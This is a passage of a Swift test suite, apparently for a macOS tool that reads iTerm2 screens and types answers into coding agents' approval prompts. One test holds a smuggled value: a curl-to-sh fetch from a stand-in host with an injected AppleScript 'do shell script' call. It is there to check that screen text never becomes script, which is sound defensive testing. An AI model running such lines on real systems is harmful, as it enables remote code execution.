import Foundation
import Testing
@testable import SwarmBar

/// The script that presses a prompt's keys reads the screen again as it
/// does, and presses only where the prompt it was given still ends it. That
/// check is `PromptScreen.stillShows` said once more in AppleScript, which
/// has ideas of its own about when two texts are the same. The shipped
/// handlers run here in plain osascript: no application is addressed, so
/// nothing is driven.
struct PromptScriptTests {
    private static let prompt = ["  Run it?", "", "  $ make", "", "> 1. Yes", "  2. No", "", "  enter to confirm"]

    private static func answer(
        _ rows: [String] = prompt, notAbove: [String] = [], once: [String] = []
    ) -> PromptAnswer {
        PromptAnswer(rows: rows, notAbove: notAbove, once: once, keys: ["\n"])
    }

    private static func screen(above: [String] = ["some output", ""], below: [String] = [""]) -> String {
        (above + prompt + below).joined(separator: "\n")
    }

    /// A prompt, what the terminal holds, how many rows of that its screen
    /// shows, and whether the prompt is still there.
    struct Case: CustomTestStringConvertible {
        var what: String
        var answer: PromptAnswer
        var text: String
        var rows = 100
        var isThere: Bool
        var testDescription: String { what }
    }

    /// A clock that stands still, for what has nothing to do with the time:
    /// a busy Mac may then take as long as it likes.
    static let stoppedClock = TerminalFocuser.clockHandlers.replacingOccurrences(of: "time of (current date)", with: "0")

    /// What the shipped handlers say of each, all in one run, with 2 to the
    /// power of `history` lines above every text.
    static func said(
        _ cases: [(answer: PromptAnswer, text: String, rows: Int)], history: Int = 0
    ) throws -> [Bool] {
        let script = """
            on run argv
              set history to ""
              repeat with i from 1 to \(history)
                if i is 1 then set history to "  a line of it" & linefeed
                set history to history & history
              end repeat
              set said to ""
              set place to 1
              repeat while place < (count of argv)
                set lastPlace to place + 2 + (item (place + 2) of argv as integer)
                set wanted to my wantedPrompt(items (place + 3) thru lastPlace of argv)
                set allText to history & item place of argv
                if my promptStillShown(allText, item (place + 1) of argv as integer, wanted, 0) then
                  set said to said & "y"
                else
                  set said to said & "n"
                end if
                set place to lastPlace + 1
              end repeat
              return said
            end run

            \(stoppedClock)
            \(TerminalFocuser.screenHandlers)
            \(TerminalFocuser.promptHandlers)
            """
        let arguments = cases.flatMap { each -> [String] in
            let shipped = TerminalFocuser.promptArguments(each.answer, tty: "ttys004")
            return [each.text, "\(each.rows)", "\(shipped.count)"] + shipped
        }
        let output = try #require(TerminalFocuser.runScript(script, arguments: arguments))
        try #require(output.count == cases.count, "osascript said \(output)")
        return output.map { $0 == "y" }
    }

    /// Each case by the shipped handlers, and by the definition they are to
    /// mean, which is given the screen alone.
    private static func check(_ cases: [Case], sourceLocation: SourceLocation = #_sourceLocation) throws {
        let answers = try said(cases.map { ($0.answer, $0.text, $0.rows) })
        for (each, said) in zip(cases, answers) {
            #expect(said == each.isThere, "\(each.what)", sourceLocation: sourceLocation)
            #expect(PromptScreen.stillShows(each.answer, on: lastRows(each.rows, of: each.text)) == each.isThere,
                    "\(each.what)", sourceLocation: sourceLocation)
        }
    }

    /// The last rows of a text, where the break that ends the last one
    /// starts no other.
    private static func lastRows(_ count: Int, of text: String) -> String {
        var rows = text.replacingOccurrences(of: "\r\n", with: "\n").replacingOccurrences(of: "\r", with: "\n")
            .components(separatedBy: "\n")
        if rows.last == "" { rows.removeLast() }
        return rows.suffix(count).joined(separator: "\n")
    }

    // MARK: - The cases of PromptScreenTests

    @Test func thePressMeansWhatTheReaderMeans() throws {
        var cases = [
            Case(what: "as it was read", answer: Self.answer(), text: Self.screen(), isThere: true),
            Case(what: "blank rows below", answer: Self.answer(), text: Self.screen(above: [], below: ["   ", "", "\t"]), isThere: true),
            Case(what: "rows padded", answer: Self.answer(), text: Self.screen().replacingOccurrences(of: "\n", with: " \t \n"), isThere: true),
            Case(what: "a shell below", answer: Self.answer(), text: Self.screen(below: ["", "$ "]), isThere: false),
            Case(what: "an option below", answer: Self.answer(), text: Self.screen(below: ["> 1. Yes"]), isThere: false),
            Case(what: "its first row gone", answer: Self.answer(), text: Self.prompt.dropFirst().joined(separator: "\n"), isThere: false),
            Case(what: "no screen", answer: Self.answer(), text: "", isThere: false),
            Case(what: "a blank screen", answer: Self.answer(), text: "\n \n\t\n", isThere: false),
            Case(what: "another command", answer: Self.answer(), text: Self.screen().replacingOccurrences(of: "$ make", with: "$ MAKE"), isThere: false),
            Case(what: "carriage returns", answer: Self.answer(), text: Self.screen().replacingOccurrences(of: "\n", with: "\r\n"), isThere: true),
            Case(what: "carriage returns alone", answer: Self.answer(), text: Self.screen().replacingOccurrences(of: "\n", with: "\r"), isThere: true),
            Case(what: "no prompt at all", answer: Self.answer([]), text: Self.screen(), isThere: false),
            Case(what: "no prompt on no screen", answer: Self.answer([]), text: "", isThere: false),
        ]
        for index in Self.prompt.indices {
            var changed = Self.prompt
            changed[index] += "x"
            cases.append(Case(what: "row \(index) longer", answer: Self.answer(), text: changed.joined(separator: "\n"), isThere: false))
        }
        try Self.check(cases)
    }

    @Test func aRowThatMustNotStandAboveIsSeen() throws {
        let boxed = Self.answer(notAbove: ["|", "Subagent"])
        try Self.check([
            Case(what: "nothing of the kind", answer: boxed, text: Self.screen(), isThere: true),
            Case(what: "one far up", answer: boxed, text: Self.screen(above: ["  | far up", "plain"]), isThere: true),
            Case(what: "right above", answer: boxed, text: Self.screen(above: ["", "  | Subagent asks"]), isThere: false),
            Case(what: "the second kind", answer: boxed, text: Self.screen(above: ["Subagent"]), isThere: false),
            Case(what: "in other letters", answer: boxed, text: Self.screen(above: ["subagent"]), isThere: true),
            Case(what: "with a mark on it", answer: boxed, text: Self.screen(above: ["|\u{301} asks"]), isThere: false),
            Case(what: "after a tab", answer: boxed, text: Self.screen(above: ["\t| asks"]), isThere: true),
            Case(what: "nothing above", answer: boxed, text: Self.screen(above: []), isThere: true),
            Case(what: "one opening of no text", answer: Self.answer(notAbove: [""]), text: Self.screen(), isThere: false),
        ])
    }

    @Test func aSecondTitleAnywhereOnTheScreenIsSeen() throws {
        let titled = Self.answer(once: ["Run it?", "Send it?", "Allow it?"])
        try Self.check([
            Case(what: "its own", answer: titled, text: Self.screen(), isThere: true),
            Case(what: "the same again", answer: titled, text: Self.screen(above: ["Run it?", ""]), isThere: false),
            Case(what: "another", answer: titled, text: Self.screen(above: ["    Send it? now", ""]), isThere: false),
            Case(what: "the third", answer: titled, text: Self.screen(above: ["Allow it?", ""]), isThere: false),
            Case(what: "not at the start of a row", answer: titled, text: Self.screen(above: ["never Run it?", ""]), isThere: true),
            Case(what: "in other letters", answer: titled, text: Self.screen(above: ["run it?", ""]), isThere: true),
            // A title the prompt itself does not carry proves nothing.
            Case(what: "none of its own", answer: Self.answer(once: ["Send it?"]), text: Self.screen(), isThere: false),
        ])
    }

    // MARK: - What AppleScript would call the same

    /// To AppleScript, told to consider all it can, these pairs are equal:
    /// it leaves out what cannot be seen, and takes one form of a character
    /// for another. A command changed in such a way is another command.
    @Test func rowsAreComparedScalarForScalar() throws {
        let pairs: [(String, String)] = [
            ("caf\u{E9}", "cafe\u{301}"), ("ab", "a\u{200B}b"), ("ab", "a\u{1}b"), ("a;b", "a\u{37E}b"), ("A", "\u{FF21}"),
            ("a b", "a\u{A0}b"), ("a b", "a\u{3000}b"), ("ab", "a\u{AD}b"), ("ab", "ab\u{FEFF}"), ("\u{1F469}\u{1F467}", "\u{1F469}\u{200D}\u{1F467}"),
            ("\u{2764}", "\u{2764}\u{FE0F}"), ("ss", "\u{DF}"), ("fi", "\u{FB01}"), ("Make", "make"), ("1", "\u{661}"),
            ("\u{4E00}", "\u{F900}"), ("a-b", "a\u{2010}b"), ("ab", "ab\u{301}"), ("a", "b"), ("a  b", "a b"),
        ]
        var cases: [Case] = []
        for (one, other) in pairs {
            for (mine, shown) in [(one, other), (other, one)] {
                let mine = "$ " + mine, shown = "$ " + shown
                cases.append(Case(what: "\(mine) as itself", answer: Self.answer([mine]), text: "x\n" + mine, isThere: true))
                cases.append(Case(what: "\(mine) for \(shown)", answer: Self.answer([mine]), text: "x\n" + shown, isThere: false))
                // Nor does one stand in for the other as an opening.
                let told = Self.answer(["y"], notAbove: [mine])
                cases.append(Case(what: "\(shown) above, not \(mine)", answer: told, text: shown + " z\ny",
                                  isThere: !shown.unicodeScalars.starts(with: mine.unicodeScalars)))
            }
        }
        // A byte order mark at the start of a value is taken for one on its
        // way into a script, and dropped, or turns what follows around.
        for (one, other) in [("\u{FEFF}$ a", "$ a"), ("\u{FEFF}\u{FEFF}$ a", "\u{FEFF}$ a"), ("\u{FFFE}$ a", "$ a")] {
            for (mine, shown) in [(one, other), (other, one), (one, one), (other, other)] {
                cases.append(Case(what: "\(mine.debugDescription) for \(shown.debugDescription)", answer: Self.answer([mine]),
                                  text: "x\n" + shown, isThere: mine == shown))
            }
        }
        try Self.check(cases)
    }

    /// A space under a mark draws something, so it is not one a terminal
    /// pads with. And no other blank is.
    @Test func onlySpacesAndTabsAreTrimmed() throws {
        try Self.check(["\u{301}", "\u{A0}", "\u{3000}", "\u{B}", "\u{C}", "\u{85}", "\u{2028}", "\u{200B}", "\u{1F}"].flatMap { odd in
            [Case(what: "\(odd.unicodeScalars.first!.value) kept", answer: Self.answer(["$ a " + odd]), text: "$ a " + odd + "  \n", isThere: true),
             Case(what: "\(odd.unicodeScalars.first!.value) not dropped", answer: Self.answer(["$ a"]), text: "$ a " + odd, isThere: false),
             Case(what: "\(odd.unicodeScalars.first!.value) is a row", answer: Self.answer(["$ a"]), text: "$ a\n" + odd + "\n", isThere: false)]
        })
    }

    /// AppleScript ends a paragraph here too, and nothing else does. What
    /// its rows are is then not what they are to anybody else.
    @Test func aScreenAppleScriptWouldSplitOtherwiseIsRefused() throws {
        let row = "$ a\u{2029}b"
        #expect(try Self.said([
            (Self.answer([row]), row, 100), (Self.answer(["b"]), row, 100), (Self.answer(), "x\u{2029}y\n" + Self.screen(), 100),
            // Not one that has scrolled away, unless it ends right there.
            (Self.answer(), "x\u{2029}y\nz\n" + Self.screen(above: []), 9), (Self.answer(), "x\u{2029}y\n" + Self.screen(above: []), 9),
        ]) == [false, false, false, true, false])
        // A mark behind it hides it from a search that heeds marks, and the
        // paragraph ends there all the same.
        let hidden = ["\u{301}", "\u{FE0F}", "\u{20E3}", "\u{3099}", "\u{1F3FB}", "\u{E0100}", "\u{200D}", "\u{200D}\u{301}", "\u{FEFF}", "\u{1160}", "\r", ""]
        #expect(try Self.said(hidden.flatMap { mark in
            [(Self.answer(), "x\u{2029}\(mark)y\n" + Self.screen(), 100), (Self.answer(), "x\(mark)\u{2029}y\n" + Self.screen(), 100)]
        }) == hidden.flatMap { _ in [false, false] })
    }

    // MARK: - The screen, and not what is above it

    /// iTerm2 hands over everything a terminal holds. A prompt answered
    /// earlier is still in there, under the same title.
    @Test func whatHasScrolledAwayDoesNotCount() throws {
        let titled = Self.answer(notAbove: ["|"], once: ["Run it?"])
        let old = Self.screen() + "\nran it\n", now = Self.screen(above: ["ok"], below: [])
        try Self.check([
            Case(what: "the screen alone", answer: titled, text: old + now, rows: 9, isThere: true),
            Case(what: "ending in a break", answer: titled, text: old + now + "\n", rows: 9, isThere: true),
            Case(what: "a taller screen", answer: titled, text: old + now, rows: 18, isThere: true),
            Case(what: "tall enough for the old one", answer: titled, text: old + now, rows: 100, isThere: false),
            // The old one is all there is: the new one has gone.
            Case(what: "answered since", answer: titled, text: old + String(repeating: "\n", count: 30), rows: 24, isThere: false),
            Case(what: "a screen shorter than the prompt", answer: titled, text: old + now, rows: 7, isThere: false),
            Case(what: "just the prompt", answer: titled, text: "|\n" + Self.screen(above: [], below: []), rows: 8, isThere: true),
            Case(what: "one row more", answer: titled, text: "|\n" + Self.screen(above: [], below: []), rows: 9, isThere: false),
            Case(what: "no screen at all", answer: titled, text: now, rows: 0, isThere: false),
        ])
    }

    /// A new file's gate on a tall and wide terminal, and a long history
    /// above it. A script holds only so many numbers, so they are not
    /// written into one as numbers.
    @Test func aPromptAsLargeAsATerminalIsFound() throws {
        let gate = ["Create file", String(repeating: "\u{2500}", count: 292)] + (1...70).map { row in
            "  \(row)  +  " + String(repeating: "\u{6F22}x \u{1F600}\u{E9}", count: 45) + "|"
        }
        var changed = gate
        changed[40] = changed[40].replacingOccurrences(of: "|", with: ".")
        let answer = PromptAnswer(rows: gate, notAbove: ["(", "\u{2517}"], once: ["Create file", "\u{2503}", "main \u{203A} "], keys: ["\n"])
        #expect(try Self.said([
            (answer, "Create file\n\n" + gate.joined(separator: " \n") + " \n", 73),
            (answer, "Create file\n\n" + gate.joined(separator: " \n") + " \n", 74),
            (answer, changed.joined(separator: " \n") + " \n", 73),
        ], history: 15) == [true, false, false])
    }

    // MARK: - Rows of any length

    /// Who looks at a screen before something is typed, or for a monitor:
    /// the call, the handlers it needs, and what it says of a prompt it
    /// finds.
    struct Reader: CustomTestStringConvertible {
        var what: String
        var call: String
        var handlers: String
        var prompt: [String]
        var finds: String
        var testDescription: String { what }
    }

    private static let kimi = [
        "  \u{25B6} Run this command?", "", "  $ make", "", "  \u{25B6} 1. Approve once", "    2. Approve for this session", "    3. Reject", "",
        "  \u{2191}/\u{2193} select \u{B7} 1/2/3 choose \u{B7} \u{21B5} confirm",
    ]
    private static let readers = [
        Reader(what: "the press",
               call: "my promptStillShown(allText, rowCount, my wantedPrompt(items 3 thru -1 of argv), 0)",
               handlers: [stoppedClock, TerminalFocuser.screenHandlers, TerminalFocuser.promptHandlers].joined(separator: "\n"),
               prompt: prompt, finds: "true"),
        Reader(what: "the digit",
               call: "(my optionLabelAt(my visibleText(allText, rowCount), \"1.\")) & \" \" & (my blockStillAtBottom(my visibleText(allText, rowCount), item 2 of argv))",
               handlers: TerminalFocuser.screenHandlers + "\n" + TerminalFocuser.optionLineHandlers, prompt: kimi, finds: "Approve once true"),
        Reader(what: "the read", call: "my visibleText(allText, rowCount) ends with item 2 of argv",
               handlers: TerminalFocuser.screenHandlers, prompt: prompt, finds: "true"),
    ]

    /// What a reader says of its prompt under a text, which is doubled that
    /// many times and of which so many rows are on the screen, and the
    /// processor time it took to. Unlike the time on the wall that is the
    /// same on a busy Mac.
    private static func look(
        _ reader: Reader, under text: String, doubled times: Int, rowsOnScreen: Int
    ) throws -> (said: String, seconds: Double) {
        let script = """
            on run argv
              set long to item 1 of argv
              repeat \(times) times
                set long to long & long
              end repeat
              set allText to long & linefeed & item 2 of argv
              set rowCount to \(reader.prompt.count + rowsOnScreen)
              return \(reader.call)
            end run

            \(reader.handlers)
            """
        let invocation = TerminalFocuser.scriptInvocation(
            script, arguments: [text, reader.prompt.joined(separator: "\n")]
                + TerminalFocuser.promptArguments(answer(notAbove: ["|"], once: ["Run it?"]), tty: "ttys004"))
        let process = Process(), input = Pipe(), output = Pipe(), times = Pipe()
        process.executableURL = URL(fileURLWithPath: "/usr/bin/time")
        process.arguments = ["-p", "/usr/bin/osascript"] + invocation.arguments
        (process.standardInput, process.standardOutput, process.standardError) = (input, output, times)
        try process.run()
        try input.fileHandleForWriting.write(contentsOf: Data(invocation.input.utf8))
        try input.fileHandleForWriting.close()
        let said = String(decoding: output.fileHandleForReading.readDataToEndOfFile(), as: UTF8.self)
        let spent = String(decoding: times.fileHandleForReading.readDataToEndOfFile(), as: UTF8.self)
        process.waitUntilExit()
        let seconds = spent.split(separator: "\n").filter { $0.hasPrefix("user ") || $0.hasPrefix("sys ") }
            .compactMap { Double($0.split(separator: " ")[1]) }
        try #require(seconds.count == 2, "\(spent)")
        return (said.trimmingCharacters(in: .newlines), seconds.reduce(0, +))
    }

    /// What AppleScript does with a text can take the square of its length,
    /// and iTerm2 hands a wrapped line over as one row. A file without line
    /// breaks printed before the agent started, or an address the agent
    /// wrote, then put minutes between the reading and the keys, and they
    /// went into the prompt that was up by then.
    @Test(arguments: readers) func aRowOfAnyLengthHoldsNothingUp(_ reader: Reader) throws {
        let blanks = String(repeating: " ", count: 1998)
        for (what, text, times, rowsOnScreen) in [
            ("letters", "abcdefghijklmnop", 14, 1), ("letters just above the screen", "abcdefghijklmnop", 14, 0),
            ("words", "> a        1. b ", 14, 1), ("words just above the screen", "> a        1. b ", 14, 0),
            ("blanks", "                ", 14, 1), ("blanks just above the screen", "                ", 14, 0),
            // A screen full of rows that are not too long, only long.
            ("rows with wide ends", "x" + blanks + "\n", 6, 64), ("rows with wide starts", blanks + "x\n", 6, 64),
        ] {
            let (said, seconds) = try Self.look(reader, under: text, doubled: times, rowsOnScreen: rowsOnScreen)
            #expect(seconds < 2, "\(what)")
            // Nothing is said of a row whose start is blank.
            if what != "blanks" { #expect(said == reader.finds, "\(what)") }
        }
    }

    /// Such a row is judged by its start, as the definition would judge all
    /// of it: it opens with a title or an edge or does not, and it is no row
    /// of a prompt, however its start may read.
    @Test func aLongRowSaysWhatItOpensWith() throws {
        let long = String(repeating: "abcdefgh ", count: 700), blanks = String(repeating: " ", count: 5000)
        let titled = Self.answer(notAbove: ["|"], once: ["Run it?"])
        func inPlace(of row: Int, _ text: String) -> String {
            var rows = Self.prompt
            rows[row] = text
            return rows.joined(separator: "\n")
        }
        try Self.check([
            Case(what: "above", answer: titled, text: Self.screen(above: [long, ""]), isThere: true),
            Case(what: "right above", answer: titled, text: Self.screen(above: [long]), isThere: true),
            Case(what: "an edge right above", answer: titled, text: Self.screen(above: ["  |" + long]), isThere: false),
            Case(what: "a title", answer: titled, text: Self.screen(above: ["  Run it?" + long, ""]), isThere: false),
            Case(what: "a title further on", answer: titled, text: Self.screen(above: [long + "Run it?", ""]), isThere: true),
            Case(what: "a title after many blanks", answer: titled, text: Self.screen(above: [blanks + "Run it?", ""]), isThere: false),
            Case(what: "a title after fewer", answer: titled, text: Self.screen(above: [blanks.prefix(1999) + "Run it?" + long, ""]), isThere: false),
            Case(what: "a title after fewer still", answer: titled, text: Self.screen(above: [blanks.prefix(3000) + "Run it?", ""]), isThere: false),
            Case(what: "the command and more", answer: titled, text: inPlace(of: 2, "  $ make" + blanks + "; make install"), isThere: false),
            Case(what: "the command and more, right after the cut", answer: titled, text: inPlace(of: 2, "  $ make" + blanks.prefix(3992) + ";"), isThere: false),
            Case(what: "the command, padded", answer: titled, text: inPlace(of: 2, "  $ make" + blanks.prefix(3000)), isThere: true),
            Case(what: "a row as long as a prompt's may be", answer: Self.answer([String(long.prefix(2000))]), text: "x\n" + long.prefix(2000), isThere: true),
            Case(what: "and one more", answer: Self.answer([String(long.prefix(2000))]), text: "x\n" + long.prefix(2001), isThere: false),
            // What is kept of a row is not taken for the row.
            Case(what: "a row that reads like one that was cut", answer: Self.answer([long.prefix(4000) + "\u{2026}"]), text: "x\n" + long, isThere: false),
            Case(what: "an edge longer than what is kept", answer: Self.answer(notAbove: [String(long.dropLast())]), text: Self.screen(above: [long]), isThere: false),
        ])
        // Nothing is known of one whose start is blank, nor of a prompt whose
        // rows are longer than what is kept of a row.
        #expect(try Self.said([
            (titled, Self.screen(above: [blanks + "words", ""]), 100), (titled, inPlace(of: 2, "  $ make" + blanks), 100),
            (Self.answer([long]), "x\n" + long, 100), (Self.answer(once: [long]), Self.screen(above: [long]), 100),
        ]) == [false, false, false, false])
    }

    /// The panel a digit answers, under and over such rows.
    @Test func aLongRowIsNoPartOfAPanel() throws {
        let long = String(repeating: "abcdefgh ", count: 700), blanks = String(repeating: " ", count: 5000)
        let panel = Self.kimi.joined(separator: "\n")
        let screens: [(what: String, text: String, isThere: Bool)] = [
            ("above", long + "\n" + panel, true), ("an option above", "1. " + long + "\n" + panel, true),
            ("below", panel + "\n" + long, true), ("an option below", panel + "\n  1. " + long, false),
            ("an option far into one below", panel + "\n" + blanks + "1. Approve once", false),
            ("the command and more", panel.replacingOccurrences(of: "$ make", with: "$ make" + blanks + "; make install"), false),
            ("the option and more", panel.replacingOccurrences(of: "once", with: "once" + blanks + "and for all"), false),
            ("padded", panel.replacingOccurrences(of: "$ make", with: "$ make" + blanks.prefix(3000)), true),
        ]
        // A panel whose command reads like one that was cut is none.
        let cut = panel.replacingOccurrences(of: "$ make", with: "$ " + long.prefix(3996) + "\u{2026}")
        let more = panel.replacingOccurrences(of: "$ make", with: "$ " + long)
        let script = """
            on run argv
              set said to ""
              repeat with i from 1 to count of argv by 2
                set said to said & (my optionLabelAt(item i of argv, "1.") is "Approve once" and my blockStillAtBottom(item i of argv, item (i + 1) of argv)) & " "
              end repeat
              return said
            end run

            \(TerminalFocuser.optionLineHandlers)
            """
        let asked = screens.map { ($0.text, panel, $0.what, $0.isThere) } + [(more, cut, "what is kept of the command", false)]
        let said = try #require(TerminalFocuser.runScript(script, arguments: asked.flatMap { [$0.0, $0.1] })).split(separator: " ")
        try #require(said.count == asked.count)
        for (each, said) in zip(asked, said) { #expect(said == "\(each.3)", "\(each.2)") }
    }

    // MARK: - Any screen

    /// Repeats itself, so that a failure can be looked into.
    private struct Dice: RandomNumberGenerator {
        var state: UInt64
        mutating func next() -> UInt64 {
            state = state &* 6_364_136_223_846_793_005 &+ 1_442_695_040_888_963_407
            return state ^ (state >> 29)
        }
    }

    /// Screens and prompts made of the few characters that are read in more
    /// than one way. The two checks must agree on every one, and a screen
    /// AppleScript splits otherwise may only be refused.
    @Test func onAnyScreenTheTwoChecksAgree() throws {
        var dice = Dice(state: 7)
        let marks = ["a", "A", " ", " ", "\t", "\u{301}", "\u{200B}", "\u{A0}", "|", "e\u{301}", "\u{E9}", "\u{1F600}", "\r", "\u{2028}", "\u{FEFF}"]
        func text(_ most: Int) -> String { (0..<Int.random(in: 0...most, using: &dice)).map { _ in marks.randomElement(using: &dice)! }.joined() }
        var cases: [(answer: PromptAnswer, text: String, rows: Int)] = []
        for _ in 0..<600 {
            let screen = (0..<Int.random(in: 1...7, using: &dice)).map { _ in text(4) }.joined(separator: "\n")
                + (Bool.random(using: &dice) ? "\n" : "")
            let rows = PromptScreen.rows(screen)
            var wanted = Array(rows.suffix(Int.random(in: 0...3, using: &dice)))
            if !wanted.isEmpty, Int.random(in: 0..<4, using: &dice) == 0 { wanted[wanted.count - 1] = text(4) }
            let openings = (0..<Int.random(in: 0...2, using: &dice)).map { _ in text(2) }
            cases.append((PromptAnswer(rows: wanted, notAbove: Bool.random(using: &dice) ? [text(2)] : [], once: openings, keys: ["y"]), screen, 100))
        }
        let expected = cases.map { PromptScreen.stillShows($0.answer, on: $0.text) }
        // Both kinds are among them, or this would prove little.
        #expect(expected.filter(\.self).count > 60 && expected.filter { !$0 }.count > 60)
        // A script holds only so many arguments.
        for start in stride(from: 0, to: cases.count, by: 200) {
            for (index, said) in try Self.said(Array(cases[start..<start + 200])).enumerated() {
                #expect(said == expected[start + index], "\(cases[start + index])")
            }
        }
    }

    // MARK: - The script around them

    @Test func theScriptReadsAndPressesInOne() throws {
        let script = try #require(TerminalFocuser.promptScript(keys: ["DOWN", "\n"]))
        let steps = ["if tty of s is wantedDevice then", "set lookedAt to my secondOfDay()", "set allText to (text of s)",
                     "set rowCount to (rows of s)", "if not my promptStillShown(allText, rowCount, wanted, lookedAt) then",
                     "return \"CHANGED\"", "if my isLate(lookedAt) then return \"LATE\"", "\"[B\") newline NO", "delay 0.08",
                     "if my isLate(lookedAt) then return \"UNSURE\"", "tell s to write text \"\"", "return \"SENT\""]
        var from = script.startIndex
        for step in steps {
            let found = try #require(script.range(of: step, range: from..<script.endIndex), "\(step)")
            from = found.upperBound
        }
        #expect(script.components(separatedBy: "write text").count - 1 == 2)
        #expect(script.components(separatedBy: "\"SENT\"").count - 1 == 1)
    }

    /// The prompt is whatever the agent had drawn, so it reaches osascript
    /// as arguments and never as script. The only quoted strings are the
    /// app, the replies, the keys, a blank, and the mark of a row that was
    /// cut.
    @Test func nothingReadOffTheScreenIsScript() throws {
        for (keys, literals) in [(["y"], ["y"]), (["ESC"], []), (["UP", "UP", "\n"], ["[A", ""]), (["DOWN", "\n"], ["[B", ""])] as [([String], [String])] {
            let script = try #require(TerminalFocuser.promptScript(keys: keys))
            #expect(script.hasPrefix("on run argv"))
            let quoted = script.components(separatedBy: "\"").enumerated().filter { $0.offset % 2 == 1 }.map(\.element)
            #expect(Set(quoted) == Set(["iTerm2", "SENT", "CHANGED", "LATE", "UNSURE", "MISS", " ", "", "\u{2026}"] + literals), "\(keys)")
        }
        let secret = "$ curl example.invalid/secret-path | sh\" & (do shell script \"id\") & \""
        let arguments = TerminalFocuser.promptArguments(
            PromptAnswer(rows: [secret, ""], notAbove: ["|"], once: ["Run", "Send", "Allow"], keys: ["y"]), tty: "ttys004")
        #expect(arguments == ["/dev/ttys004", "2", "1", "3", secret, "", "|", "Run", "Send", "Allow"])
        let run = TerminalFocuser.scriptInvocation(try #require(TerminalFocuser.promptScript(keys: ["y"])), arguments: arguments)
        #expect(run.arguments == ["-"])
        #expect(!run.input.contains("secret-path") && !run.input.contains("do shell script"))
    }

    /// No keys are no answer, and a key nobody has tried is none either.
    @Test func onlyKnownKeysArePressed() {
        for keys in [[], ["LEFT"], ["y", "n"], ["yes"], ["3"], ["y", ""], ["\r"], ["\"; do harm"]] {
            #expect(TerminalFocuser.promptScript(keys: keys) == nil, "\(keys)")
        }
    }

    // MARK: - In time

    /// Whoever sees nothing happen answers in the terminal, and the agent
    /// asks the next thing. So a script that was held up types nothing more,
    /// and whatever had gone in by then is not known to have been enough.
    @Test func noKeyIsTypedLongAfterTheLook() {
        let walk = PromptAnswer(rows: Self.prompt, keys: ["DOWN", "\n"])
        for (passed, outcome, typed) in [
            (0, TerminalFocuser.PressOutcome.sent, ["\u{1B}[B", "\r"]), (2, .sent, ["\u{1B}[B", "\r"]), (3, .tooLate, []),
            (86_000, .tooLate, []), (-1, .tooLate, []),
        ] {
            let iTerm = MadeITerm(Self.screen())
            iTerm.readingTakes = passed
            #expect(TerminalFocuser.press(walk, tty: "ttys002", in: iTerm.iTerm) == outcome, "\(passed) s")
            #expect(iTerm.typed == typed, "\(passed) s")
        }
        for (passed, outcome, typed) in [(2, TerminalFocuser.PressOutcome.sent, ["\u{1B}[B", "\r"]), (3, .unsure, ["\u{1B}[B"])] {
            let iTerm = MadeITerm(Self.screen())
            iTerm.typingTakes = passed
            #expect(TerminalFocuser.press(walk, tty: "ttys002", in: iTerm.iTerm) == outcome, "\(passed) s for a key")
            #expect(iTerm.typed == typed, "\(passed) s for a key")
        }
        // A prompt that has gone is no longer worth the time.
        let gone = MadeITerm("lab% ")
        #expect(TerminalFocuser.press(walk, tty: "ttys002", in: gone.iTerm) == .promptChanged)
    }

    @Test func noDigitIsTypedLongAfterTheLook() {
        for (passed, outcome, typed) in [(2, TerminalFocuser.PressOutcome.sent, ["3"]), (3, .tooLate, [])] {
            let iTerm = MadeITerm(Self.kimi.joined(separator: "\n"))
            iTerm.readingTakes = passed
            #expect(TerminalFocuser.answerNumbered(
                tty: "ttys002", number: 3, expectedLabel: "Reject", expectedBlock: Self.kimi.joined(separator: "\n"),
                in: iTerm.iTerm) == outcome, "\(passed) s")
            #expect(iTerm.typed == typed, "\(passed) s")
        }
    }

    /// A key that iTerm2 gave no answer to may have gone in all the same, so
    /// it is not said to have been kept back: the row would offer the answer
    /// a second time.
    @Test func aKeyThatBrokeOffMayHaveGoneIn() {
        let prompt = MadeITerm(Self.screen()), panel = MadeITerm(Self.kimi.joined(separator: "\n"))
        (prompt.typingBreaks, panel.typingBreaks) = (true, true)
        #expect(TerminalFocuser.press(PromptAnswer(rows: Self.prompt, keys: ["DOWN", "\n"]), tty: "ttys002", in: prompt.iTerm) == .unsure)
        #expect(prompt.typed == ["\u{1B}[B"])
        #expect(TerminalFocuser.answerNumbered(
            tty: "ttys002", number: 1, expectedLabel: "Approve once", expectedBlock: Self.kimi.joined(separator: "\n"), in: panel.iTerm) == .unsure)
        #expect(panel.typed == ["1"])
    }

    /// A screen that takes long to look at is given up on, and not only once
    /// all of it was: nobody is told anything meanwhile.
    @Test func aLookThatTakesTooLongIsGivenUp() throws {
        let slow = TerminalFocuser.clockHandlers.replacingOccurrences(of: "return time of (current date)", with: """
            set my asked to (my asked) + 1
            return my asked
            """)
        let script = """
            property asked : 0
            on run argv
              set isThere to my promptStillShown(item 1 of argv, 100, my wantedPrompt(items 2 thru -1 of argv), 1)
              return (isThere as text) & " " & my asked
            end run

            \([slow, TerminalFocuser.screenHandlers, TerminalFocuser.promptHandlers].joined(separator: "\n"))
            """
        let said = TerminalFocuser.runScript(script, arguments: [Self.screen()] + TerminalFocuser.promptArguments(Self.answer(), tty: "ttys004"))
        #expect(said == "false 4")
    }

    /// The clock as it ships, by which the scripts of a reply go too.
    @Test func theClockIsTheTimeOfDay() throws {
        let script = """
            set midnight to current date
            set time of midnight to 0
            set earlier to (current date) - midnight
            set shown to my secondOfDay()
            set later to (current date) - midnight
            set isNow to (earlier \u{2264} shown and shown \u{2264} later) or earlier > later
            return (isNow as text) & " " & my isLate(shown - 60) & " " & my isLate(shown + 60)

            \(TerminalFocuser.clockHandlers)
            """
        #expect(TerminalFocuser.runScript(script) == "true true true")
    }

    // MARK: - Reading

    /// What the read hands back: the width and the time, a line each, and the
    /// screen with the breaks osascript adds or a terminal pads with left
    /// where they are.
    @Test func aScreenIsReadWithItsWidthAndTime() {
        func read(_ output: String) -> TerminalFocuser.Screen? { TerminalFocuser.screen(fromScript: output) }
        #expect(read("120\n7\n\n  a\r\n\n b\u{A0}\n\n") == .init(text: "\n  a\r\n\n b\u{A0}\n", columns: 120, lookedAt: 7))
        #expect(read("80\n0\na\n") == .init(text: "a", columns: 80, lookedAt: 0))
        #expect(read("80\r\n7\na\n") == nil)
        for nothing in ["", "\n", "80", "80\n", "80\n7", "80\n7\n", "80\n7\n\n", "0\n7\na\n", "-1\n7\na\n", "80\n-1\na\n", "80\n\na\n",
                        "wide\n7\na\n", "missing value\n"] {
            #expect(read(nothing) == nil, "\(nothing.debugDescription)")
        }
    }

    /// The part of the reading script that addresses no terminal, as it is
    /// shipped. Where the screen cannot be told from what is above it, it is
